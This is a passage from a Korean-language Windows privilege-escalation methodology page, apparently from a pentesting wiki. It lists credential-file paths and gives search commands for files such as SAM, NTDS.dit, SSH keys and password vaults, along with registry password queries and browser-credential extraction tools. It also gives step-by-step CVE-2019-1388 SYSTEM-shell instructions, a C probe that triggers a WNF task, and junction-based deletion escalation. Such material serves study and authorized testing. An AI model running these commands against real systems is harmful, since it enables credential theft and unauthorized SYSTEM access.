%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Password Safe 확장자를 제외한 파일명 목록 변형

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Password Safe v3 데이터베이스는 일반적으로 `.psafe3` 확장자를 사용합니다. 파일 이름이 일치하면 암호화된 볼트 후보로 취급하세요. 해당 파일이 있다고 해서 파일을 읽거나 잠금을 해제하거나 저장된 자격 증명을 사용할 수 있다는 뜻은 아닙니다. 이러한 파일이 저장된 위치를 검토할 때는 접근 가능한 사용자 프로필과 구성된 파일 공유 루트를 확인하세요.

읽을 수 있는 KeePass `.kdbx` 파일 역시 암호화된 볼트의 단서일 뿐입니다. 잠금을 해제하려면 실제 마스터 암호와 구성된 키 파일 또는 계정 인증 요소가 필요합니다. 승인된 검토에서 항목에 LM:NT 해시 쌍이 발견되면, [패스 더 해시](../ntlm/README.md#pass-the-hash)를 고려하기 전에 지정된 계정과 NT 해시가 최신이며 대상의 NTLM 서비스에서 허용되는지 확인하세요. 볼트 항목만으로는 관리자 또는 SYSTEM 권한이 부여되지 않습니다. 원격 서비스 액세스, 계정 권한, 별도의 서비스 실행 단계도 모두 갖춰져야 합니다. 목록에는 볼트 경로와 읽기 가능 여부를 보고하고, 데이터베이스나 저장된 자격 증명을 출력하지 마세요.

제안된 파일을 모두 검색하세요:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Password Safe 확장자를 제외한 검색 명령 변형

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>휴지통의 자격 증명

휴지통 내부의 자격 증명을 찾기 위해 휴지통도 확인해야 합니다.

접근 가능한 휴지통 항목에서 이름에 자격 증명이 명시된 파일뿐 아니라 삭제된 백업과 구성 아카이브도 확인하세요. 유용한 `.7z`, `.zip` 또는 `.rar` 백업은 몇 달 전에 만들어졌고 평범한 파일 이름을 사용했을 수 있습니다. Windows는 원래 경로와 삭제 시간을 `$I` 레코드에 저장하고, 삭제된 파일은 짝을 이루는 `$R` 항목에 저장합니다. 아카이브를 열기 전에 메타데이터와 현재 계정의 읽기 액세스 권한을 확인하세요. 표시 여부는 볼륨, 사용자 SID 및 파일 권한에 따라 달라지므로 목록이 비어 있다고 해서 복구 가능한 백업이 없다는 뜻은 아닙니다. 아카이브 이름은 검토 후보로 취급하고, 유효한 비밀 정보가 들어 있다는 증거로 간주하지 마세요.

접근 가능한 삭제된 `.pfx` 파일은 **코드 서명**의 단서가 될 수도 있습니다. 접근 가능한 개인 키가 들어 있다면 해당 키로 변경된 PowerShell 스크립트에 서명할 수 있습니다. [PowerShell에서 코드 서명 인증서를 사용하려면 개인 키가 필요하며](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), 또한 [AppLocker 게시자 규칙은 서명자의 ID와 규칙 범위를 평가합니다](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). 계정 간 실행이 성립하려면 현재 계정이 해당 스크립트를 수정할 수 있어야 하고, 스크립트와 대상 계정에 대해 결과 서명을 허용하는 유효한 규칙이 있어야 하며, 예약된 작업이나 그 밖의 높은 권한을 가진 실행 주체가 실제로 스크립트를 실행해야 합니다. `.pfx` 파일 이름, 인증서 주체 또는 쓰기 가능한 스크립트만으로는 이러한 연결 고리가 성립하지 않습니다. 개인 키 자료를 열거나 작업을 트리거하기 전에 메타데이터, ACL, 정책 및 예약된 명령을 검토하세요.

또한 접근 가능한 메시징 클라이언트 프로필 데이터베이스, 메모 및 수신 파일에서 자격 증명의 단서를 검토하세요. BitLocker 복구 키 내보내기는 HTML 또는 TXT로 저장될 수 있으며, 때로는 이름이 지정된 백업 아카이브 안에 들어 있습니다. 이러한 자료는 오래된 백업이 들어 있는 별도의 암호화된 데이터 볼륨에 접근할 수 있게 해 줄 수 있습니다. 접근 권한이 있는 경우에만 볼륨을 살펴보고 보관하세요. 백업에 `NTDS.dit`가 포함되어 있다면 오프라인 도메인 자격 증명을 복구하려면 [백업 및 권한 있는 그룹 워크플로](../active-directory-methodology/privileged-groups-and-token-privileges.md)에 설명된 대로 일치하는 `SYSTEM` 하이브도 필요합니다. 파일 이름과 잠긴 볼륨만으로는 사용할 수 있는 복구 키나 도메인 백업이 존재한다고 단정할 수 없습니다.

여러 프로그램에 저장된 **암호를 복구**하려면 다음을 사용할 수 있습니다. [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>레지스트리 내부

**자격 증명이 있을 수 있는 기타 레지스트리 키**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**레지스트리에서 OpenSSH 키 추출.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>브라우저 기록

**Chrome 또는 Firefox**의 암호가 저장된 데이터베이스가 있는지 확인해야 합니다.\
**Chrome, Edge 또는 Firefox**의 암호가 저장된 데이터베이스가 있는지 확인해야 합니다.\
또한 브라우저의 방문 기록, 북마크 및 즐겨찾기도 확인하세요. 그곳에 **암호가** 저장되어 있을 수도 있습니다.

현재 사용자의 일반적인 Edge **Default** 프로필에서 `Login Data`는 `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`에 있고, `Local State`는 상위 `User Data` 디렉터리에 있습니다. [Microsoft는 기본 프로필 위치를 문서화하고 있습니다](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars). 다른 프로필을 사용하거나 `UserDataDir` 정책을 설정하면 위치가 달라질 수 있습니다. 파일이 있다는 사실은 자격 증명 저장소가 있을 가능성을 보여줄 뿐입니다. 파일을 읽을 수 있는지, 해당 사용자의 DPAPI 컨텍스트나 다른 승인된 키 자료에 접근할 수 있는지, 저장된 로그인이 더 높은 권한을 가진 계정에 속하는지 확인하세요. 경로만 열거하면 데이터베이스를 열거나 복호화된 암호를 출력할 필요가 없습니다.

Firefox의 경우, [Mozilla 문서에 따르면](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) 프로필의 `key4.db`와 `logins.json`은 각각 짝을 이루는 키 파일과 암호화된 로그인 파일입니다. 파일이 있다는 사실은 단서일 뿐입니다. 두 파일을 모두 읽을 수 있는지, 저장된 항목이 있는지, 자격 증명을 사용할 수 있다고 결론 내리기 전에 기본 암호(Primary Password)가 키를 보호하는지 확인하세요. 복구한 자격 증명이 도메인 계정에 속한다면, 해당 계정의 실효 그룹 제어 권한과 그룹의 [LAPS 암호 읽기 또는 복호화 권한](../active-directory-methodology/laps.md)을 별도로 검토하세요. 브라우저 흔적만으로는 관리자 권한을 얻을 경로가 있다고 단정할 수 없습니다.

브라우저에서 암호를 추출하는 도구:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**COM DLL 덮어쓰기**

**컴포넌트 개체 모델(COM)** 은 Windows 운영 체제에 내장된 기술로, 서로 다른 언어로 작성된 소프트웨어 구성 요소 간의 **상호 통신**을 지원합니다. 각 COM 구성 요소는 **클래스 ID(CLSID)로 식별**되며, 각 구성 요소는 인터페이스 ID(IID)로 식별되는 하나 이상의 인터페이스를 통해 기능을 제공합니다.

COM 클래스와 인터페이스는 각각 레지스트리의 **HKEY\CLASSES\ROOT\CLSID** 및 **HKEY\CLASSES\ROOT\Interface** 아래에 정의되어 있습니다. 이 레지스트리는 **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.** 을 병합하여 생성됩니다.

이 레지스트리의 CLSID 안에서 하위 레지스트리인 **InProcServer32**를 찾을 수 있습니다. 여기에는 **DLL**을 가리키는 **기본값**과 **ThreadingModel**이라는 값이 있으며, 이 값은 **Apartment** (단일 스레드), **Free** (다중 스레드), **Both** (단일 또는 다중 스레드) 또는 **Neutral** (스레드 중립)일 수 있습니다.

![브라우저 기록 - COM DLL 덮어쓰기: 이 레지스트리의 CLSID 안에서 하위 레지스트리인 InProcServer32를 찾을 수 있습니다. 여기에는 DLL을 가리키는 기본값과 값이 있습니다...](<../../images/image (729).png>)

실행될 **DLL을 덮어쓸 수 있다면** , 해당 DLL이 다른 사용자에 의해 실행될 경우 **권한을 상승시킬** 수 있습니다.

공격자가 지속성 메커니즘으로 COM 하이재킹을 사용하는 방법을 알아보려면 다음을 확인하세요:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**파일 및 레지스트리에서 일반 비밀번호 검색**

**파일 내용 검색**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**특정 파일 이름으로 파일 검색**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**레지스트리에서 키 이름과 비밀번호 검색**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>비밀번호 검색 도구

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials)은 **msf** 플러그인입니다. 이 플러그인은 피해자 시스템에서 자격 증명을 검색하는 모든 Metasploit POST 모듈을 **자동으로 실행**하도록 만들었습니다.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)는 이 페이지에서 언급한 비밀번호가 포함된 모든 파일을 자동으로 검색합니다.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne)은 시스템에서 비밀번호를 추출하는 또 다른 훌륭한 도구입니다.

[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) 도구는 이 데이터를 일반 텍스트로 저장하는 여러 도구(PuTTY, WinSCP, FileZilla, SuperPuTTY, RDP)의 **세션**, **사용자 이름** 및 **비밀번호**를 검색합니다.

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>유출된 핸들

**SYSTEM 권한으로 실행되는 프로세스가** **모든 권한**으로 새 프로세스(`OpenProcess()`)를 연다고 상상해 보세요. 동일한 프로세스를 통해 **새 프로세스도 생성할 수 있으며** (`CreateProcess()`), **이 프로세스는 낮은 권한으로 실행되지만 주 프로세스의 열려 있는 모든 핸들을 상속합니다**.\
그런 다음 **권한이 낮은 프로세스에 대한 모든 권한이 있다면**, `OpenProcess()`로 생성된 **권한이 있는 프로세스의 열린 핸들**을 가져와 **셸코드를 삽입할 수 있습니다**.\
[이 취약점을 **탐지하고 악용하는 방법**에 관한 자세한 내용은 이 예제를 참조하세요.](leaked-handle-exploitation.md)\
[권한 수준이 서로 다른 상태로 상속된 프로세스 및 스레드의 열린 핸들(모든 권한에 한정되지 않음)을 테스트하고 악용하는 방법에 대한 보다 자세한 설명은 **이 게시물**을 참조하세요](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>명명된 파이프 클라이언트 가장

**파이프**라고 하는 공유 메모리 세그먼트는 프로세스 간 통신과 데이터 전송을 가능하게 합니다.

Windows에는 **명명된 파이프**라는 기능이 있어, 서로 관련 없는 프로세스가 서로 다른 네트워크를 통해서도 데이터를 공유할 수 있습니다. 이는 **명명된 파이프 서버**와 **명명된 파이프 클라이언트**의 역할이 정의된 클라이언트/서버 아키텍처와 유사합니다.

**클라이언트**가 파이프를 통해 데이터를 보내면, 파이프를 설정한 **서버**는 필요한 **SeImpersonate** 권한이 있다는 전제하에 **클라이언트**의 신원을 **가장**할 수 있습니다. 흉내 낼 수 있는 파이프를 통해 통신하는 **권한 있는 프로세스**를 찾아내면, 직접 설정한 파이프와 해당 프로세스가 상호 작용할 때 그 프로세스의 신원을 가장해 **더 높은 권한을 획득**할 수 있습니다. 이러한 공격을 수행하는 방법은 [**여기**](named-pipe-client-impersonation.md)와 [**여기**](#from-high-integrity-to-system)에서 유용한 가이드를 확인할 수 있습니다.

또한 다음 도구를 사용하면 **Burp와 같은 도구로 명명된 파이프 통신을 가로챌 수 있습니다:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **그리고 이 도구를 사용하면 권한 상승 취약점을 찾기 위해 모든 파이프를 나열하고 확인할 수 있습니다** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrv 원격 DWORD 쓰기를 통한 RCE

서버 모드의 Telephony 서비스(TapiSrv)는 `\\pipe\\tapsrv`(MS-TRP)를 노출합니다. 원격에서 인증된 클라이언트는 메일 슬롯 기반 비동기 이벤트 경로를 악용해 `ClientAttach`를 `NETWORK SERVICE`가 쓸 수 있는 기존 파일 어디에나 임의의 **4바이트 쓰기**를 수행하도록 바꿀 수 있습니다. 그런 다음 Telephony 관리자 권한을 얻고 서비스로 임의의 DLL을 로드할 수 있습니다. 전체 흐름은 다음과 같습니다.

- `pszDomainUser`를 쓰기 가능한 기존 경로로 설정한 `ClientAttach` → 서비스가 `CreateFileW(..., OPEN_EXISTING)`를 통해 해당 파일을 열고 비동기 이벤트 쓰기에 사용합니다.
- 각 이벤트는 `Initialize`의 공격자 제어 `InitContext`를 해당 핸들에 씁니다. `LRegisterRequestRecipient`(`Req_Func 61`)로 회선 앱을 등록하고, `TRequestMakeCall`(`Req_Func 121`)을 트리거한 뒤 `GetAsyncEvents`(`Req_Func 0`)로 가져옵니다. 이후 등록을 해제하거나 종료하여 결정론적 쓰기를 반복합니다.
- `C:\Windows\TAPI\tsec.ini`의 `[TapiAdministrators]`에 자신을 추가하고 다시 연결한 다음, 임의의 DLL 경로를 지정해 `GetUIDllName`을 호출하면 `NETWORK SERVICE` 권한으로 `TSPI_providerUIIdentify`를 실행할 수 있습니다.

자세한 내용:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>기타

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Windows에서 실행 가능한 파일 확장자

다음 페이지를 확인하세요 **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Markdown 렌더러를 통한 프로토콜 핸들러 / ShellExecute 악용

`ShellExecuteExW`로 전달되는 클릭 가능한 Markdown 링크는 위험한 URI 처리기(`file:`, `ms-appinstaller:` 또는 등록된 모든 스킴)를 실행하고 현재 사용자 권한으로 공격자가 제어하는 파일을 실행할 수 있습니다. 자세한 내용:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**암호 검색을 위한 명령줄 모니터링**

사용자 계정으로 셸을 얻으면 예약된 작업이나 다른 프로세스가 실행되면서 **명령줄에 자격 증명을 전달**할 수 있습니다. 아래 스크립트는 2초마다 프로세스 명령줄을 수집하고 이전 상태와 현재 상태를 비교해 차이점을 출력합니다.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>프로세스에서 암호 탈취하기

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>낮은 권한의 사용자에서 NT\AUTHORITY SYSTEM으로 (CVE-2019-1388) / UAC 우회

그래픽 인터페이스(콘솔 또는 RDP)를 사용할 수 있고 UAC가 활성화되어 있다면, 일부 Microsoft Windows 버전에서는 권한이 없는 사용자로 터미널이나 "NT\AUTHORITY SYSTEM"과 같은 다른 프로세스를 실행할 수 있습니다.

이 취약점 하나로 권한 상승과 UAC 우회를 동시에 수행할 수 있습니다. 또한 아무것도 설치할 필요가 없으며, 이 과정에서 사용되는 바이너리는 Microsoft가 서명하고 배포한 것입니다.

영향을 받는 시스템은 다음과 같습니다:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

이 취약점을 악용하려면 다음 단계를 수행해야 합니다:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

필요한 파일과 정보는 모두 다음 GitHub 저장소에 있습니다:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>관리자 중간 무결성 수준에서 높은 무결성 수준으로 / UAC 우회

무결성 수준에 대해 **알아보려면 여기를 읽어 보세요**:


{{#ref}}
integrity-levels.md
{{#endref}}

그런 다음 **UAC 및 UAC 우회에 대해 알아보려면 여기를 읽어 보세요**:


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>제공되는 루트 디렉터리에 디렉터리 접합 업로드

애플리케이션이 예측 가능한 업로드 하위 디렉터리를 만들고, 호출자가 제공한 파일 이름으로 그 안에 파일을 쓴 다음 파일을 처리할 수 있습니다. 권한이 낮은 사용자가 서버 측 쓰기가 이루어지기 전에 해당 하위 디렉터리를 삭제하고 NTFS 접합으로 바꿀 수 있다면, 쓰기가 접합을 따라 웹에서 제공되는 디렉터리로 들어갈 수 있습니다. 서버가 해당 파일 형식을 실행하는 경우, 그 위치에 놓인 스크립트는 웹 서비스의 ID로 실행될 수 있습니다. 이는 애플리케이션별 임의 쓰기 경계입니다. 업로드 디렉터리가 쓰기 가능하거나 기존 접합이 있다는 사실만으로는 이를 입증할 수 없습니다.

업로드 처리기에서 정확한 경로 구성과 시점을 확인하고, 사용자가 해당 하위 디렉터리를 삭제하고 만들 수 있는 유효 권한, 대상의 유효 ACL, 쓰기 작업이 재분석 지점을 따라가는지, 그리고 웹 서버가 대상 위치의 파일을 실행하는지 확인하세요. 쓰기 작업을 수행하는 프로세스와 웹 서버의 프로세스 ID를 각각 확인하세요. 수동 인벤토리로 디렉터리 ACL과 재분석 메타데이터를 확인할 수는 있지만, 처리기의 동작이나 향후 접합 교체를 입증할 수는 없습니다. 실행이 서비스 계정으로 이루어진다면 별도의 토큰 권한 경로를 고려하기 전에 **실제 프로세스 토큰**을 확인하세요.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>WNF로 트리거되는 권한 있는 예약 작업의 정리

수동 실행이 거부되는 예약 작업에도 권한이 없는 사용자가 작동시킬 수 있는 트리거가 있을 수 있습니다. 권한 있는 작업을 감사할 때는 작업의 XML을 내보내고 작업 DACL, 보안 주체, 동작뿐 아니라 **모든** 트리거를 검사하세요. 특히 `WnfStateChangeTrigger`는 Windows 알림 기능(Windows Notification Facility, WNF) 상태를 지정합니다. 해당 보안 설정 가능 상태에서 현재 사용자가 업데이트를 게시하도록 허용하는 경우, `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>에도 불구하고 사용자는 구성된 ID로 작업을 간접적으로 시작할 수 있습니다.

예를 들어 Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` 작업은 SYSTEM으로 실행되었고, 일반 사용자가 WNF 상태 `7508BCA32C079E41`를 업데이트하도록 허용했으며, Recall이 비활성화된 상태에서도 `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`를 검사했습니다.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

도달 가능성을 테스트하려면 `ZwUpdateWnfStateData`를 `ntdll.dll`에서 확인하고, 8바이트 상태 이름에 빈 업데이트를 제출한 다음 반환 상태를 작업의 마지막 실행 데이터 또는 Procmon 활동과 대조하세요. 다음의 축약된 프로브는 Recall 작업 예시의 바이트 시퀀스를 사용합니다. 테스트 대상 작업에 대해 내보낸 바이트로 바꾸세요.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>재귀적 정리를 권한 있는 삭제로 전환

유용한 기본 요소는 트리거 자체가 아니라 공격자가 제어하는 디렉터리를 인수로 받는 권한 있는 정리 루틴입니다. 열거부터 마지막 변경까지 작업을 추적하세요. 프로필/세션 검색, 와일드카드로 선택된 하위 항목, `SHCreateItemFromParsingName`, `IFileOperation::DeleteItem`은 사전에 확인된 경로명을 나중에 재귀적으로 따라갈 것임을 보여 주는 강력한 지표입니다. 하위 항목을 신뢰할 수 있는 디렉터리 핸들을 기준으로 열어 삭제 전에 검증하지 않으면, 공격자는 열거와 사용 사이에 경로 해석을 바꿀 수 있습니다.<sup>[[43]](#references)</sup>

아래에 설명된 [oplock, junction 및 Object Manager 심볼릭 링크 치환](#from-folder-contents-delete-to-system-eop)과 WNF 트리거를 함께 살펴보세요. oplock은 정리 루틴이 정상적인 하위 항목을 선택한 뒤 일시 중지시키고, 쓰기가 가능한 상위 디렉터리가 교체되면, 재개된 권한 있는 삭제 작업은 `\RPC Control`을 거쳐 보호 대상에 도달합니다. Recall 체인에서는 이를 통해 문서화된 MSI 롤백 기법에 필요한 `C:\Config.Msi`를 SYSTEM 권한으로 삭제할 수 있었습니다.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>중첩된 하위 항목은 얕은 재분석 지점 수정의 허점을 이용합니다

공격자가 제어하는 루트와 바로 아래 하위 항목만 검증해서는 경로명을 사용하는 재귀 삭제를 안전하게 만들 수 없습니다. 검증된 객체는 정상 상태로 유지하고 junction/oplock 치환을 그 아래의 추가 하위 항목으로 옮기세요. 그러면 `IFileOperation::DeleteItem`은 결국 검증되지 않은 하위 항목에 도달해 새 대상으로 이동합니다. CVE-2026-20941은 바로 이러한 불완전한 수정으로 인해 발생했습니다. 첫 번째 Recall 패치에서 `UKP`와 GUID 형식의 디렉터리를 검증했지만 기존 재귀 삭제 작업은 그대로 남겨 두었습니다.<sup>[[43]](#references)</sup>

안전한 패턴은 이미 신뢰할 수 있는 디렉터리 핸들을 기준으로 **모든 하위 항목**을 열고, 최종적으로 해석된 경로/객체를 가져와 검증한 다음, 검증된 해당 핸들에 삭제 표시를 적용하는 것입니다. 경로 접두부를 검증한 뒤 경로명을 사용하는 재귀 삭제로 돌아가지 마세요. 패치를 검토할 때는 실제 호출 지점의 구조체도 살펴보세요. 이 사례에서 `OBJECT_ATTRIBUTES` 호출 시점에 `NtCreateFile`를 런타임 검사한 결과, `RootDirectory`가 NULL이 아니고 이름 `{GUID}\\secure_file.lock`이 상대 경로임이 확인되었습니다. 이는 두 번째 `FILE_DELETE_ON_CLOSE` 기본 요소가 있다고 시사한 오해의 소지가 있는 디컴파일 결과를 반박합니다.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>임의 폴더 삭제/이동/이름 변경에서 SYSTEM 권한 상승까지

다음 기술은 [**이 블로그 게시물에서**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) 설명되어 있으며, 악용 코드는 [**여기에서 확인할 수 있습니다**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

